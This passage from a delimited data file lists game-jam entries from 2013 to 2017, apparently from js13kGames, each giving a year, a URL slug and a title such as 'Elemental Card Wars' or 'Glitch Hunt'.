King\x1f2013\x1ethe-bad-luck-game\x1fThe Bad Luck Game\x1f2013\x1ederpspacenine\x1fDerpSpaceNine\x1f2013\x1ecandy-wrapper\x1fCandy Wrapper\x1f2013\x1earena013\x1fArena013\x1f2013\x1eoutaluq\x1fOutaluq\x1f2013\x1elate-runner\x1fLate Runner\x1f2013\x1etanks\x1fTanks\x1f2013\x1edeath-march-100-days\x1fDeath March 100 days\x1f2013\x1estalinebingo\x1fStalineBingo\x1f2013\x1eelemental-vanguard\x1fElemental Vanguard\x1f2014\x1espace-journey\x1fSpace Journey\x1f2014\x1espinelements\x1fspinElements\x1f2014\x1ewandermaze\x1fWandermaze\x1f2014\x1ebutton-football\x1fButton Football\x1f2014\x1eelements-craft\x1fElements Craft\x1f2014\x1esuper-cute-bubble-pets-from-hell\x1fSuper Cute Bubble Pets from Hell\x1f2014\x1evirtual-war\x1fVirtual War\x1f2014\x1ecryptomania-game-of-thrones-quotes\x1fCryptomania - Game of Thrones Quotes\x1f2014\x1espider-busters\x1fSpider Busters\x1f2014\x1eshield-maiden\x1fShield Maiden\x1f2014\x1ethe-end-of-the-world\x1fThe END of the WORLD\x1f2014\x1ewhistleblower\x1fWhistleblower\x1f2014\x1efuco\x1fFuco\x1f2014\x1eparticularism\x1fParticularism\x1f2014\x1eblast-13-kilobytes\x1fBlast 13 kilobytes\x1f2014\x1echibi-battlemonsters\x1fChibi Battlemonsters\x1f2014\x1ecircle-of-elements\x1fcircle of elements\x1f2014\x1ethe-elemental-quest\x1fThe Elemental Quest\x1f2014\x1eisometric-fish-eye-fractal-flight-simulator\x1fIsometric Fish-eye Fractal Flight Simulator\x1f2014\x1emandala-horse-saga\x1fMandala Horse Saga\x1f2014\x1esilly-goose-and-moose\x1fSilly Goose and Moose\x1f2014\x1eoh-well\x1fOh Well!\x1f2014\x1eair-fury\x1fAir Fury\x1f2014\x1epolar-defender\x1fPolar Defender\x1f2014\x1eturtles-cant-skate\x1fTurtles can't skate\x1f2014\x1eelement-war\x1fElement War\x1f2014\x1epong\x1fPong\x1f2014\x1ecanvas-elevator-traffic-simulator\x1fCanvas Elevator Traffic Simulator\x1f2014\x1espiral13k\x1fSpiral13k\x1f2014\x1eelemental-card-wars\x1fElemental Card Wars\x1f2014\x1eduel-of-elements\x1fDuel of Elements\x1f2014\x1estrata\x1fStrata\x1f2014\x1espare-me\x1fSpare Me\x1f2014\x1eelementary\x1fElementary\x1f2014\x1ecave-explorer\x1fCave Explorer\x1f2014\x1eplanty\x1fPlanty\x1f2014\x1equintessence\x1fQuintessence\x1f2014\x1eelements-crusader\x1fElements Crusader\x1f2014\x1ealchemixer\x1fAlcheMixer\x1f2014\x1epeanball\x1fPeanball\x1f2014\x1ebreaking-brad\x1fBreaking Brad\x1f2014\x1eoptical-elusion\x1fOptical Elusion\x1f2014\x1eelemental-stone\x1fElemental Stone\x1f2014\x1ecompact-conflict\x1fCompact Conflict\x1f2014\x1eextreme-mini-massacre\x1fEXTREME MINI MASSACRE\x1f2014\x1egame-of-life-fight-to-the-death\x1fGame of Life: Fight To The Death\x1f2014\x1edreaming-of-fire\x1fDreaming of Fire\x1f2014\x1ebricks\x1fBricks\x1f2014\x1eadmiral-schiffchen\x1fAdmiral Schiffchen\x1f2014\x1ebattleship-earth-simulator\x1fBattleship Earth Simulator\x1f2014\x1eelementium\x1fElementium\x1f2014\x1ethe-jolly-rogier\x1fThe Jolly Rogier\x1f2014\x1eelum\x1fElum\x1f2014\x1elittle-element-game\x1fLittle Element Game\x1f2014\x1eescape-the-pit\x1fEscape the pit\x1f2014\x1eelement-puzzle\x1fElement Puzzle\x1f2014\x1efutris\x1ffuTris\x1f2014\x1eelementalist\x1fElementalist\x1f2014\x1eorbcraft13k\x1forbCraft13k\x1f2014\x1eforce-of-elementals\x1fForce of Elementals\x1f2014\x1ewisp\x1fWisp\x1f2014\x1espellcast-away\x1fspellCast Away\x1f2014\x1epest-control-weasels\x1fPest Control : Weasels\x1f2014\x1ebuzzoff\x1fBuzzOff!\x1f2014\x1eelements-out\x1fElements Out\x1f2014\x1eheal-the-world\x1fHeal The World\x1f2014\x1eibex\x1fIBEX\x1f2014\x1ewoe-war-of-elements\x1fWoE - War of Elements\x1f2014\x1etower-defense\x1fTower Defense\x1f2014\x1eshadow-ball\x1fShadow Ball\x1f2014\x1epariah\x1fPariah\x1f2014\x1eelemental-memory\x1fElemental Memory\x1f2014\x1egenesis\x1fGenesis\x1f2014\x1ethe-earth-invader\x1fThe Earth Invader\x1f2014\x1edark-legend\x1fDark Legend\x1f2014\x1eaquatic-beast-force\x1fAquatic Beast Force\x1f2014\x1esurviving-the-elements\x1fSurviving the elements\x1f2014\x1ealchemist-defence\x1falchemist defence\x1f2014\x1eradial\x1fRadial\x1f2014\x1eclick-the-four-element\x1fClick the four element\x1f2014\x1eelemental-drop-down\x1fElemental Drop Down\x1f2014\x1esiopa\x1fSiopa\x1f2014\x1ecrasis\x1fCRASIS\x1f2014\x1espace-invaders-reimagined\x1fSpace Invaders - Reimagined\x1f2014\x1espaceships\x1fSPACESHIPS!\x1f2014\x1egravity\x1fGravity\x1f2014\x1eelemental-block-shooters\x1fElemental Block Shooters\x1f2014\x1equintessential\x1fQuintessential\x1f2014\x1emission\x1fMission\x1f2014\x1e4-elements-tower-defense\x1f4 elements tower defense\x1f2014\x1ejolly-rogier-shipwrecked\x1fJolly Rogier: Shipwrecked\x1f2014\x1ejumbit\x1fJumbit\x1f2014\x1ewheelements\x1fWheelements\x1f2014\x1eelemental-office\x1fElemental Office!\x1f2014\x1etile-score\x1fTile Score\x1f2014\x1efast-way-to-die\x1fFast way to die\x1f2014\x1egodai-the-five-great\x1fGodai - The five great\x1f2014\x1etribes-life\x1fTribes Life\x1f2014\x1eclash-of-elements\x1fClash Of Elements\x1f2014\x1eneptune-blue\x1fNeptune Blue\x1f2014\x1ealchemists-nightmare\x1fAlchemist's Nightmare\x1f2014\x1egunship13k\x1fGunship13k\x1f2014\x1etiny-dungeon\x1fTiny Dungeon\x1f2014\x1evier-wizard-wars\x1fVIER - Wizard Wars\x1f2014\x1eincredibird\x1fINCREDIBIRD\x1f2014\x1eterraform\x1fTerraform\x1f2014\x1elittle-tank-war\x1fLittle Tank War\x1f2014\x1eap11\x1fap11\x1f2014\x1ewind-rider\x1fWind Rider\x1f2014\x1epowers-combined\x1fPowers Combined\x1f2014\x1efewa\x1fFEWA\x1f2014\x1ethe-amazing-mole\x1fThe Amazing Mole\x1f2014\x1elabirynth\x1fLabirynth\x1f2014\x1erescue-copter\x1fRescue Copter\x1f2014\x1etonality\x1fTonality\x1f2014\x1esalvation-of-fallen-angel\x1fSalvation Of Fallen Angel\x1f2014\x1eelematter\x1fElematter\x1f2014\x1ematch-circle\x1fMatch Circle\x1f2014\x1ecolorsquare\x1fcolorSquare\x1f2014\x1ea-verse-on-leverage\x1fA Verse on Leverage\x1f2014\x1espace-burn\x1fSpace Burn\x1f2014\x1efelicity-and-the-fifth-element-love\x1fFelicity and the Fifth Element: Love\x1f2014\x1esurveyor\x1fSurveyor\x1f2014\x1ethe-minion-escapes\x1fThe Minion Escapes\x1f2014\x1eroad-the-game\x1fRoad: The Game\x1f2014\x1ejarl\x1fJarl\x1f2014\x1ebest-game-ever-of-all-time-ever\x1fBest Game Ever. Of All Time. Ever.\x1f2014\x1esuper-pinto-rally-racer\x1fSuper Pinto Rally Racer\x1f2014\x1egravity-control\x1fGravity Control\x1f2015\x1etank-wars-reversal\x1fTank wars: reversal\x1f2015\x1ebubble-zup\x1fBUBBLE ZUP\x1f2015\x1edesrever\x1fdesreveR\x1f2015\x1etime-mit\x1fTIME || ƎMIT\x1f2015\x1eits-raining-boxes\x1fIt's Raining... Boxes?!\x1f2015\x1erelink\x1fRelink\x1f2015\x1eblind-spot-dodge\x1fBlind-spot Dodge\x1f2015\x1eimmoveable-puncher-man\x1fImmoveable Puncher Man\x1f2015\x1esuper-peach-world\x1fSuper Peach World\x1f2015\x1ereverse-ground-battle\x1fReverse Ground Battle\x1f2015\x1efirelite\x1ffirelite\x1f2015\x1ereversed\x1fReversed\x1f2015\x1eflappy-box\x1fFlappy Box\x1f2015\x1ejuan-vs-the-trump\x1fJuan vs. The Trump\x1f2015\x1eword-blast\x1fWord Blast\x1f2015\x1etetris\x1fTetRis\x1f2015\x1ekfish\x1fkfish\x1f2015\x1eblissful-llama-arena\x1fBlissful Llama Arena\x1f2015\x1eballs-juggle\x1fBalls juggle!\x1f2015\x1esobanko\x1fSobanko\x1f2015\x1elose-to-win\x1fLose to win\x1f2015\x1emiss-city\x1fMiss City\x1f2015\x1eregravy\x1fReGravy\x1f2015\x1eboball\x1fBoball\x1f2015\x1etime-worm\x1fTime Worm!\x1f2015\x1ecaptain-nicebeard-the-reverse-pirate\x1fCaptain Nicebeard, The Reverse Pirate\x1f2015\x1eevent-horizon\x1fEvent horizon\x1f2015\x1epowdered-toast-man-13k\x1fPowdered Toast Man 13k\x1f2015\x1ebattle-of-mages-in-the-unireverse\x1fBattle of Mages in the UniReverse\x1f2015\x1er3v3rs3-it\x1fR3V3RS3 IT\x1f2015\x1eglitchtris\x1fGlitchtris\x1f2015\x1ecaptain-reverso\x1fCaptain Reverso\x1f2015\x1ereuniverse\x1fReUniVerse\x1f2015\x1ereverse-gravity-ninja\x1fReverse Gravity Ninja\x1f2015\x1ereverse-the-darkness\x1fReverse the Darkness\x1f2015\x1etaxi-drift\x1fTaxi Drift\x1f2015\x1edrakes-quest\x1fDrake's quest 🏃\x1f2015\x1epoust\x1fPoust\x1f2015\x1ethe-cursed-mirror\x1fThe Cursed Mirror\x1f2015\x1eparatec-systems\x1fParaTec Systems\x1f2015\x1enommon-brothers\x1fNommon Brothers\x1f2015\x1ereered\x1fRE*ER*ED\x1f2015\x1egeoquiz\x1fGeoQuiz\x1f2015\x1edungeon-advisor\x1fDungeon Advisor\x1f2015\x1egravity-golf\x1fGravity Golf\x1f2015\x1ereversed-words\x1fReversed Words\x1f2015\x1ereverse-parking\x1fReverse Parking\x1f2015\x1ethe-water-tap-game\x1fThe Water Tap Game\x1f2015\x1eshapes-love-numbers\x1fShapes Love Numbers\x1f2015\x1egalactic-backfire\x1fGalactic Backfire\x1f2015\x1eroad-blocks\x1fRoad Blocks\x1f2015\x1epapertron\x1fPAPERTRON\x1f2015\x1einvertagon\x1fInvertagon\x1f2015\x1ememory-level\x1fMemory Level\x1f2015\x1etatd\x1fTATD\x1f2015\x1ereversal\x1fReversal\x1f2015\x1eroboflip\x1fRoboFlip\x1f2015\x1ehsur\x1fHsur\x1f2015\x1ereverse-world\x1fReverse World\x1f2015\x1ereverse-g-block\x1fReverse G Block\x1f2015\x1eraw-space\x1fraw | space\x1f2015\x1ecargo-72\x1fcargo-72\x1f2015\x1enot-so-epic-car-adventure\x1fNot So Epic Car Adventure\x1f2015\x1echrono-bomb\x1fChrono Bomb\x1f2015\x1eglyph-o-tron\x1fGLYPH-O-TRON\x1f2015\x1epixelships\x1fPixelShips\x1f2015\x1emario-catch\x1fMario Catch\x1f2015\x1edrawbacks\x1fDrawbacks\x1f2015\x1ezodiac-13\x1fZodiac 13\x1f2015\x1ehow-the-did-you-get-there\x1fHow the **** did you get there?\x1f2015\x1ea-driving-game-where-actually-your-car-is-the-worst\x1fA DRIVING GAME WHERE ACTUALLY YOUR CAR IS THE WORST\x1f2015\x1ethe-odul-mages\x1fThe Odul Mages\x1f2015\x1espace-sredavni\x1fSpace Sredavni\x1f2015\x1ereversal-probe\x1freversal probe\x1f2015\x1ebridge-the-gap\x1fBridge The Gap\x1f2015\x1ereversed-the-game\x1fReversed: The Game\x1f2015\x1enika\x1fNika\x1f2015\x1ecapture-the-flag\x1fCapture The Flag\x1f2015\x1esimon\x1fSimon\x1f2015\x1eparity-ship\x1fParity Ship\x1f2015\x1evoid\x1fVoid\x1f2015\x1ereverse-maze\x1fReverse Maze\x1f2015\x1edesrever1\x1fdesrever1\x1f2015\x1etrapventure\x1fTrapventure\x1f2015\x1erunes-vs-stuff\x1fRunes vs Stuff\x1f2015\x1ebackwards-adventure\x1fBackwards Adventure\x1f2015\x1echesspursuit\x1fChessPursuit\x1f2015\x1ei-am-geoffrey\x1fI Am Geoffrey!\x1f2015\x1etime-pong\x1fTIME PONG\x1f2015\x1efalling-down\x1fFalling Down\x1f2015\x1eant-realm\x1fAnt Realm\x1f2015\x1enova-runner\x1fNova Runner\x1f2015\x1eits-a-lovely-day-for-a-drive\x1fIt's a Lovely Day for a Drive\x1f2015\x1efantastic-monster-chronicles\x1fFantastic Monster Chronicles\x1f2015\x1ereverse-gravity\x1fREVERSE GRAVITY\x1f2015\x1eribbit-smash\x1fRibbit Smash\x1f2015\x1eplease-die\x1fPlease, die\x1f2015\x1ebhb\x1fbhb\x1f2015\x1eghosts\x1fGhosts\x1f2015\x1ezompocalypse\x1fZompocalypse\x1f2015\x1ebubble-jumper\x1fBubble Jumper\x1f2015\x1etiny-stealth\x1fTiny Stealth\x1f2015\x1esimple-construction\x1fSimple Construction\x1f2015\x1emen-in-maze\x1fMen In Maze\x1f2015\x1efalling-blocks\x1fFalling Blocks\x1f2015\x1erogue-reversal\x1fRogue Reversal\x1f2015\x1ebreaker-panel\x1fBreaker-Panel\x1f2015\x1ecastle-climb\x1fCastle Climb\x1f2015\x1edigger\x1fDigger\x1f2015\x1emove-my-world\x1fMove my World\x1f2015\x1eshapewars\x1fShapewars\x1f2015\x1edie-to-born\x1fDie to Born\x1f2015\x1ewithout-reverser\x1fWithout reverser\x1f2015\x1ewho-would-you-choose\x1fWho would you choose ?\x1f2015\x1erotatris\x1frotatris\x1f2015\x1ereversed-ice-throwers\x1fReversed Ice Throwers\x1f2015\x1edriftversed\x1fdriftversed\x1f2015\x1efruit-rev\x1fFruit rev.\x1f2015\x1egip-desrever\x1fGip Desrever\x1f2015\x1enbody\x1fnbody\x1f2015\x1eeugor\x1fEugor\x1f2015\x1ebehind-asteroids-the-dark-side\x1fBehind Asteroids — The Dark Side\x1f2015\x1egrav-bot\x1fGrav Bot\x1f2015\x1esuper-dragon-rescue\x1fSuper Dragon Rescue\x1f2015\x1ewizard-tower\x1fWizard Tower\x1f2015\x1eanti-gravity-kittens\x1fAnti Gravity Kittens\x1f2015\x1ewoom\x1fWooM\x1f2015\x1ereversed-sandwich-maker\x1fReversed Sandwich Maker\x1f2015\x1ethe-keeper\x1fThe Keeper\x1f2015\x1ereverse-emerald-mine\x1fReverse Emerald Mine\x1f2015\x1edutch-dredge\x1fDutch Dredge\x1f2015\x1eriversed\x1fRiversed\x1f2015\x1emess\x1fMESS\x1f2015\x1edisposition\x1fDisposition\x1f2015\x1emud-bowl-derby\x1fMud Bowl Derby\x1f2015\x1eanti-paradox-run\x1fAnti-Paradox Run\x1f2015\x1ebokosan\x1fBokosan\x1f2015\x1emineroads\x1fMineRoads\x1f2015\x1ealivenloaded\x1fAlive'n'Loaded\x1f2015\x1eescape-from-flip-city\x1fEscape from Flip City\x1f2015\x1ebombs-away\x1fBombs Away\x1f2015\x1eroulette\x1fRoulette\x1f2015\x1ereverse-td\x1fReverse TD\x1f2015\x1egeektactoe\x1fGeekTacToe\x1f2015\x1eflippy\x1fFlippy\x1f2015\x1esquared-lines-js13k-reversed\x1fSquared Lines js13k Reversed\x1f2015\x1evertex-connector\x1fVertex Connector\x1f2015\x1eturnometry\x1fTurnometry\x1f2015\x1echanging-world\x1fChanging World\x1f2015\x1eshoot-back\x1fShoot Back\x1f2015\x1ewhistlers-motive\x1fWhistler's Motive\x1f2015\x1etexas-holdem\x1fTexas Hold'em\x1f2015\x1enomis\x1fNomis\x1f2015\x1evisible-co\x1fVisible & Co.\x1f2015\x1ereverse-and-try-again\x1fReverse and Try Again\x1f2015\x1enort\x1fNort\x1f2015\x1ecachoras-revenge\x1fCachoras Revenge\x1f2015\x1eoverpowered\x1fOverpowered\x1f2015\x1emug-gniwech\x1fMug-gniwech\x1f2015\x1emage-2016\x1fMage 2016\x1f2016\x1emess-my-brain\x1fMess My Brain\x1f2016\x1eanti-virus\x1fAnti Virus\x1f2016\x1esave-the-matrix\x1fSave the Matrix\x1f2016\x1estar-hopper-glitch-jump\x1fStar Hopper: Glitch Jump\x1f2016\x1eglitch-cube\x1fGlitch Cube\x1f2016\x1eglitchicken\x1fGLITCHICKEN\x1f2016\x1ecoffee-chaser\x1fCoffee Chaser\x1f2016\x1eupsidedown\x1fupside_down\x1f2016\x1etouconect\x1fTouconect\x1f2016\x1elow-res-party\x1fLOW RES PARTY!\x1f2016\x1eglitched-15\x1fGlitched 15\x1f2016\x1ethe-spear-of-time\x1fThe Spear of Time\x1f2016\x1eah-kin-glitch\x1fAh Kin Glitch\x1f2016\x1e26-games-in-1\x1f26 Games in 1\x1f2016\x1esave-the-semicolon\x1fSave the Semicolon\x1f2016\x1ecommander-crash\x1fCommander Crash\x1f2016\x1earena-of-glothad\x1fArena of Glothad\x1f2016\x1eshort-circuit\x1fShort Circuit\x1f2016\x1eglitch-buster\x1fGlitch Buster\x1f2016\x1etheos-escape\x1fTheo's Escape\x1f2016\x1eglitch-torpedo\x1fGlitch torpedo\x1f2016\x1eglitch-hunt\x1fGlitch Hunt\x1f2016\x1econtrol\x1fControl\x1f2016\x1eescape-from-maze-13\x1fEscape from Maze 13\x1f2016\x1eglitch-maze\x1fglitch maze\x1f2016\x1epirates-of-the-glitchy-sea\x1fPirates of the Glitchy Sea\x1f2016\x1eglitchcon\x1fGlitchcon\x1f2016\x1ephosphorus-dating\x1fPhosphorus Dating\x1f2016\x1epulse\x1fPULSE\x1f2016\x1eglitch\x1fglitch\x1f2016\x1ecomplicit\x1fComplicit\x1f2016\x1e0xdead\x1f0xDEAD\x1f2016\x1eflip-flop\x1fflip-flop\x1f2016\x1esuper-best-whatever\x1fsuper best ... whatever\x1f2016\x1eevade-the-glitch\x1fEvade The Glitch\x1f2016\x1esilly-little-tanks\x1fSilly Little Tanks\x1f2016\x1ebubble-trap\x1fBubble Trap!\x1f2016\x1erobo-wars\x1fRobo Wars\x1f2016\x1eflappy-ball\x1fFlappy Ball\x1f2016\x1edeglitcher13k\x1fdeglitcher13k\x1f2016\x1eshnake\x1fS(H|N)AKE\x1f2016\x1er-e-n-e-g-a-d-e\x1fR e n e g a d e\x1f2016\x1ecycles\x1fCycles\x1f2016\x1eroad-to-pixel\x1fRoad to Pixel\x1f2016\x1ecouch-2048\x1fCouch 2048\x1f2016\x1eday-of-the-glitch\x1fDay Of The Glitch\x1f2016\x1etrick-that-tome\x1fTrick That Tome\x1f2016\x1eglitchy-control\x1fGlitchy Control\x1f2016\x1etreasure-hunt\x1fTreasure Hunt\x1f2016\x1emexico-escape\x1fMexico Escape\x1f2016\x1eglitchformer\x1fGlitchformer\x1f2016\x1esuper-chrono-portal-maker\x1fSuper Chrono Portal Maker\x1f2016\x1esave-the-forest\x1fSave The Forest\x1f2016\x1enomis-2\x1fNomis 2\x1f2016\x1emini-space\x1fmini space\x1f2016\x1enexus-overload\x1fNexus overload\x1f2016\x1ebuggy-snake\x1fBuggy SnAkE\x1f2016\x1ecompetitive-typo-annihilation\x1fCompetitive Typo Annihilation\x1f2016\x1espace-tribute\x1fSpace Tribute\x1f2016\x1espace-glitchy-invaders\x1fSpace Glitchy Invaders\x1f2016\x1ebaloon-operator\x1fBaloon operator\x1f2016\x1ediamond-run\x1fDiamond Run\x1f2016\x1epopnoid\x1fPopnoid\x1f2016\x1eglitch-rabbit\x1fGlitch Rabbit\x1f2016\x1efind-that-glitch\x1fFind That Glitch\x1f2016\x1einternal-error\x1fInternal Error\x1f2016\x1eradiation\x1fRadiation\x1f2016\x1eyouve-been-glitched\x1fYou've Been Glitched\x1f2016\x1efix-the-glitch\x1fFix the Glitch\x1f2016\x1eglitch-in-virtual-reality\x1fGlitch in Virtual Reality\x1f2016\x1eblade-gunner\x1fBlade Gunner\x1f2016\x1eglitch-wizard\x1fGlitch Wizard\x1f2016\x1esuper-glitch-box\x1fSuper Glitch Box\x1f2016\x1eglitch-arena\x1fGlitch Arena\x1f2016\x1ea-bad-day-for-frank\x1fA bad day for Frank\x1f2016\x1eyoctopets\x1fyoctoPets\x1f2016\x1elevel-10\x1fLevel 10\x1f2016\x1eblib-blupper\x1fBlib Blupper\x1f2016\x1ecosmic-shooters\x1fCosmic Shooters\x1f2016\x1eglitchsquad\x1fGlitchSquad\x1f2016\x1eprison-escape\x1fPrison Escape\x1f2016\x1emaz\x1fMaz\x1f2016\x1esave-my-duck\x1fSave My Duck\x1f2016\x1eglitch-drive\x1fGlitch Drive\x1f2016\x1ebombslide\x1fBombslide\x1f2016\x1eremember\x1fRemember\x1f2016\x1eglitch-hunters\x1fGlitch Hunters\x1f2016\x1edouble-vision\x1fDouble Vision\x1f2016\x1eoverclockexe\x1fOVERCLOCK.EXE\x1f2016\x1eocular-glitch\x1fOcular Glitch\x1f2016\x1esunburn\x1fSunBurn\x1f2016\x1erobot-time-machine\x1fRobot time machine\x1f2016\x1eglitch-n-destroy\x1fGlitch 'n Destroy\x1f2016\x1eglitch-blob\x1fGlitch Blob\x1f2016\x1eomega-glitch\x1fOmega Glitch\x1f2016\x1emy-first-pong-game\x1fMy first pong game\x1f2016\x1ebroken-bounty\x1fBroken Bounty\x1f2016\x1erobo-slayer-3000\x1fROBO SLAYER 3000\x1f2016\x1ehorizontal-timing\x1fHorizontal Timing\x1f2016\x1ebe-the-wind\x1fBe The Wind!\x1f2016\x1emidnight-pizza-temptation\x1fmidnight pizza temptation\x1f2016\x1elone-guard-the-software\x1fLone Guard - The Software\x1f2016\x1eglitch-yeagers\x1fGlitch Yeagers\x1f2016\x1egive-me-my-face-back\x1fGive me my face back!\x1f2016\x1ecyber-shmup\x1fCyber Shmup\x1f2016\x1eglitcher\x1fGlitcher\x1f2016\x1eomega-13k\x1fOmega 13K\x1f2016\x1eshuttle-power-dash\x1fShuttle Power Dash\x1f2016\x1egl1tchexe\x1fgl1tch.exe\x1f2016\x1eskipn-glitch\x1fSkip'n Glitch\x1f2016\x1espacetime\x1fSpacetime\x1f2016\x1eradiospace-failure\x1fRadiospace Failure\x1f2016\x1enight-shift-barista\x1fNight Shift Barista\x1f2016\x1ecybergrid-13\x1fCybergrid-13\x1f2016\x1eglitch-switcher\x1fGlitch Switcher\x1f2016\x1eglitch-in-outer-space\x1fGlitch in outer space\x1f2016\x1etonder\x1fTonder\x1f2016\x1ebear-be-gone-2000\x1fBear-Be-Gone 2000\x1f2016\x1eglitch-warrior\x1fGlitch Warrior\x1f2016\x1eglitch-guy\x1fGlitch Guy\x1f2016\x1epatchnotes\x1fPatchNotes\x1f2016\x1eholosim\x1fHoloSim\x1f2016\x1ebuggytar\x1fbuggytar\x1f2016\x1eneon-runner-84\x1fNeon Runner '84\x1f2016\x1etritetris-a-game-that-extends-from-tetris\x1fTritetris - A game that extends from Tetris\x1f2017\x1eclick-me\x1fClick Me!\x1f2017\x1elost-in-space\x1flost in space\x1f2017\x1elost-in-confusion\x1fLost in Confusion\x1f2017\x1ecastaway\x1fCastaway\x1f2017\x1eformation-absent\x1fFormation Absent\x1f2017\x1eall-is-not-lost\x1fAll is not lost.\x1f2017\x1efinding-precious\x1fFinding Precious\x1f2017\x1ecat-meow\x1fcat meow\x1f2017\x1ea-kings-journey-chapter-3-trapped-poisoned\x1fA King's Journey: Chapter 3: Trapped & Poisoned\x1f2017\x1ethief-city\x1fThief city\x1f2017\x1ecurvy\x1fCurvy\x1f2017\x1eive-lost-my-parents\x1fI’ve lost my parents!\x1f2017\x1espacefield-league\x1fSpacefield League\x1f2017\x1elost-cards\x1fLost Cards\x1f2017\x1ethe-lost-elephant\x1fThe Lost Elephant\x1f2017\x1eare-you-lost\x1fAre You Lost?\x1f2017\x1elost-beacons\x1fLost Beacons\x1f2017\x1edarkened-path\x1fDarkened Path\x1f2017\x1econcentration-lost\x1fConcentration Lost\x1f2017\x1eludo\x1fLudo\x1f2017\x1eeyesore\x1fEYESORE!\x1f2017\x1eexplorer-camp\x1fExplorer camp\x1f2017\x1eyou-are-lost\x1fYou Are Lost\x1f2017\x1eaelbahkat-the-lost-islands\x1fÆlbahkat: The Lost Islands\x1f2017\x1elost-in-labyrinth\x1fLost In Labyrinth\x1f2017\x1eincurable\x1fIncurable\x1f2017\x1elost-in-guam\x1fLost in Guam\x1f2017\x1elost-tab-the-evil-autoplaying-video-strikes-again\x1fLost Tab: The Evil Autoplaying Video Strikes Again\x1f2017\x1etrapped-in-the-hyperdimensional-maze\x1fTrapped in the Hyperdimensional Maze\x1f2017\x1ekey-locked\x1fKey Locked\x1f2017\x1elost-path\x1fLost Path\x1f2017\x1elost-in-cyberspace\x1fLost in CYBERSPACE\x1f2017\x1ethe-lost-samurai\x1fThe Lost Samurai\x1f2017\x1efighter-planes\x1fFighter planes\x1f2017\x1eworld-lost\x1fWorld Lost\x1f2017\x1eemma-3d\x1fEmma-3D\x1f2017\x1eillusion-click\x1fIllusion Click\x1f2017\x1ethe-bestial-temple\x1fThe bestial temple\x1f2017\x1elost\x1fLost\x1f2017\x1ecoconutty\x1fCoconutty\x1f2017\x1egreedy-circles-the-maze-of-riches\x1fGreedy Circles: The maze of riches\x1f2017\x1elost-in-obstacles\x1fLost in obstacles\x1f2017\x1elost-colors\x1fLost Colors\x1f2017\x1etextual-enlightenment\x1fTextual Enlightenment\x1f2017\x1eshot-before-death\x1fShot Before Death\x1f2017\x1elost-sanity\x1fLost Sanity\x1f2017\x1elost-in-jungle\x1fLost in Jungle\x1f2017\x1eawesome\x1fA.W.E.S.O.M.E\x1f2017\x1ethey-are-lost\x1fThey Are Lost\x1f2017\x1elost-pixels\x1fLost Pixels\x1f2017\x1evr-racing\x1fVR Racing\x1f2017\x1eepic-loot\x1fEpic Loot\x1f2017\x1elost-square-adventures\x1fLost Square Adventures\x1f2017\x1eescape-from-hell\x1fEscape from Hell\x1f2017\x1ewandering-moon\x1fWandering Moon\x1f2017\x1ea-snake\x1fA-Snake\x1f2017\x1ea-tourist-in-paris\x1fA Tourist in Paris\x1f2017\x1eraider-of-the-lost-gems\x1fRaider of the Lost Gems\x1f2017\x1epacman-lost-in-tiles\x1fPacman lost in tiles\x1f2017\x1ejust-go-straight\x1fJust go straight\x1f2017\x1elost-cruise\x1fLost Cruise\x1f2017\x1everloren\x1fVerloren\x1f2017\x1elost-in-squares\x1fLost in squares\x1f2017\x1eearth-the-orbitless-planet\x1fEarth - the orbitless planet\x1f2017\x1ewhere-were-going-we-do-need-roads\x1fWhere We're Going, We Do Need Roads\x1f2017\x1elost-characters\x1fLost Characters\x1f2017\x1egive-space\x1fGive Space\x1f2017\x1ehave-you-missed-the-tutorial-for-life\x1fHave you missed the TUTORIAL for life?\x1f2017\x1elost-soul\x1fLost Soul\x1f2017\x1elost-bricks\x1fLOST BRICKS\x1f2017\x1elost-islands\x1fLost Islands\x1f2017\x1elost-on-stranger-terra\x1fLost on Stranger Terra\x1f2017\x1elost-in-colors\x1fLost In Colors\x1f2017\x1elost-and-angry\x1fLOST AND ANGRY\x1f2017\x1elost-in-the-forest-dungeon\x1fLost In The Forest Dungeon\x1f2017\x1eneon-dungeon\x1fNeon Dungeon\x1f2017\x1ethe-walls-are-lasers\x1fThe Walls Are Lasers\x1f2017\x1elost-in-the-stars\x1fLost in the Stars\x1f2017\x1eget-lost-hombre\x1fGet Lost Hombre!\x1f2017\x1ea-day-in-the-life\x1fA Day In The Life\x1f2017\x1ejust-plane-astray\x1fJust Plane Astray\x1f2017\x1esplitter\x1fSplitter\x1f2017\x1eadrift\x1fAdrift\x1f2017\x1ewinkie-lost-in-space\x1fWinkie - Lost in Space\x1f2017\x1elost-drifter\x1fLost Drifter\x1f2017\x1efear-the-dark\x1fFear the Dark\x1f2017\x1elost-time\x1fLost Time\x1f2017\x1ethe-lost-packets\x1fThe Lost Packets\x1f2017\x1elost-in-the-woods\x1fLost in the woods\x1f2017\x1elost-pacman\x1fLost Pacman\x1f2017\x1esave-the-lost-friend\x1fSave the Lost Friend\x1f2017\x1edont-let-your-dreams-be-memes\x1fDon't let your dreams be memes\x1f2017\x1emindflash\x1fMindFlash\x1f2017\x1eway-home\x1fWay Home\x1f2017\x1elost-love\x1fLost Love\x1f2017\x1elabyio\x1fLabyIO\x1f2017\x1elost-connection\x1fLost Connection\x1f2017\x1erun-chicken-run\x1fRun Chicken Run\x1f2017\x1ethe-lost-diamonds\x1fThe Lost Diamonds\x1f2017\x1elost-color-click\x1fLost Color Click\x1f2017\x1elost-square\x1fLost Square\x1f2017\x1esquare\x1fSquare\x1f2017\x1elost-in-eternity\x1fLost in Eternity\x1f2017\x1edivine-descent\x1fDivine Descent\x1f2017\x1elost-in-the-woods-ascii-style\x1fLost in the Woods ASCII style\x1f2017\x1efortress-fracture\x1fFortress Fracture.\x1f2017\x1erogue-scavenger13k\x1fRogue Scavenger13K\x1f2017\x1ethe-forest\x1fThe Forest\x1f2017\x1ewhozfast\x1fWhozFast\x1f2017\x1escribble\x1fScribble\x1f2017\x1elost-in-vim\x1fLost in Vim\x1f2017\x1eadrift-to-the-abyss\x1fAdrift to the Abyss\x1f2017\x1elost-treasure\x1fLost Treasure\x1f2017\x1epath-finder\x1fPath Finder\x1f2017\x1elost-in-a-space-odyssey\x1fLost in a Space Odyssey\x1f2017\x1esearch-of-sounds\x1fSearch of Sounds\x1f2017\x1eblackbox-lost-particles\x1fBlackbox: Lost Particles\x1f2017\x1elost-squares\x1fLost Squares\x1f2017\x1elost-battle\x1fLost Battle\x1f2017\x1eescape\x1fEscape\x1f2017\x1elost-island\x1fLost Island\x1f2017\x1elost-in-the-maze\x1fLost in the Maze\x1f2017\x1ecolor-switch\x1fColor 